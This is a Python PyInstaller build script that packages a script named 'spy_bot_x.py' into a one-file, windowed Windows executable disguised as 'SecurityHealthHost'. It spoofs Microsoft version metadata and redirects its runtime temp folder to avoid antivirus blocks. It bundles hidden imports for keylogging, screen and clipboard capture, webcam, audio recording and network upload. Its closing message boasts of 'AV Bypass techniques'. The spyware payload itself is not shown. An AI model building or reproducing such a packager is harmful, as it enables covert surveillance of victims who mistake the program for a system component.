import PyInstaller.__main__
import os
import sys
import shutil
import time

# --- MAIN CONFIGURATION (Hardened Version) ---
SCRIPT_NAME = "spy_bot_x.py"
EXE_NAME = "SecurityHealthHost"  # EXE name is heavily disguised
ICON_FILE = "shield.ico"
VERSION_FILE = "version_info.txt"
RESULT_FOLDER = "Hardened Bot Output"

# Additional asset files that MUST be bundled into the EXE
ASSETS = [
    "alarm.wav",
    "joko.wav",
    "banner.png"
]

# Libraries often missed by PyInstaller's auto-detection
HIDDEN_IMPORTS = [
    # pynput
    "pynput.keyboard._win32",
    "pynput.mouse._win32",
    # opencv
    "cv2",
    # pyautogui
    "pyautogui",
    "pyscreeze",
    # psutil
    "psutil",
    # requests
    "requests",
    # PIL / Pillow
    "PIL",
    "PIL._imaging",
    "PIL._tkinter_finder",
    "PIL.ImageGrab",
    # pywin32 sub-modules (CRITICAL — often missed)
    "win32api",
    "win32event",
    "win32clipboard",
    "winerror",
    "pythoncom",
    "win32con",
    "win32gui",
    # sounddevice
    "sounddevice",
    # numpy
    "numpy",
    # tkinter
    "tkinter",
    "_tkinter",
    # stdlib modules that are sometimes missed
    "zipfile",
    "wave",
]

def build():
    # Fix Windows console encoding to prevent errors on special characters
    if sys.stdout.encoding and sys.stdout.encoding.lower() != 'utf-8':
        try:
            sys.stdout.reconfigure(encoding='utf-8')
        except Exception:
            pass

    print(f"--- STARTING HARDENED BUILD: {EXE_NAME} ---")
    
    # 1. Clean old output folders to prevent conflicts
    folders_to_clean = ["build", "dist", RESULT_FOLDER]
    for folder in folders_to_clean:
        if os.path.exists(folder):
            print(f"[CLEAN] Removing {folder}...")
            try:
                if os.path.isdir(folder):
                    shutil.rmtree(folder)
                else:
                    os.remove(folder)
            except Exception as e:
                print(f"[WARN] Failed to clean {folder}: {e}")

    # 2. Ensure the main script file exists
    if not os.path.exists(SCRIPT_NAME):
        print(f"[ERROR] Script file not found: {SCRIPT_NAME}")
        return

    # 3. Prepare base PyInstaller parameters
    params = [
        SCRIPT_NAME,
        '--noconfirm',
        '--onefile',
        '--windowed',
        f'--name={EXE_NAME}',
        # Redirect tmpdir to AppData to avoid AV blocks in %TEMP%
        f'--runtime-tmpdir={os.path.join(os.environ.get("LOCALAPPDATA", "."), "WinRTTemp")}',
    ]

    # 4. Attach icon file if it exists
    if os.path.exists(ICON_FILE):
        params.append(f'--icon={ICON_FILE}')
    
    # 5. Attach version info file (Microsoft metadata spoofing)
    if os.path.exists(VERSION_FILE):
        params.append(f'--version-file={VERSION_FILE}')

    # 6. Bundle asset files
    for asset in ASSETS:
        if os.path.exists(asset):
            params.append(f'--add-data={asset}{os.pathsep}.')
            print(f"[OK] Asset bundled: {asset}")

    # 7. Add hidden imports
    for imp in HIDDEN_IMPORTS:
        params.append(f'--hidden-import={imp}')

    # 8. Run PyInstaller
    print("\n[BUILD] Bundling Hardened version... Please wait...\n")
    try:
        PyInstaller.__main__.run(params)
        
        time.sleep(3)
        
        if os.path.exists("dist"):
            # Rename output folder with retry logic
            for i in range(5):
                try:
                    if os.path.exists(RESULT_FOLDER):
                        if os.path.isdir(RESULT_FOLDER):
                            shutil.rmtree(RESULT_FOLDER)
                        else:
                            os.remove(RESULT_FOLDER)
                    os.rename("dist", RESULT_FOLDER)
                    print(f"[OK] 'dist' folder renamed to '{RESULT_FOLDER}'")
                    break
                except Exception as e:
                    if i == 4: raise e
                    print(f"[WARN] Attempt {i+1} failed to rename folder, retrying...")
                    time.sleep(2)
        
        if os.path.exists("build"):
            shutil.rmtree("build")
            
        spec_file = f"{EXE_NAME}.spec"
        if os.path.exists(spec_file):
            os.remove(spec_file)

        print("\n" + "="*30)
        print(f"[SUCCESS] HARDENED BUILD COMPLETED!")
        print(f"File: {RESULT_FOLDER}/{EXE_NAME}.exe")
        print("This build includes AV Bypass techniques & Microsoft metadata spoofing.")
        print("="*30)
    except Exception as e:
        print(f"[ERROR] Build failed: {e}")

if __name__ == "__main__":
    build()
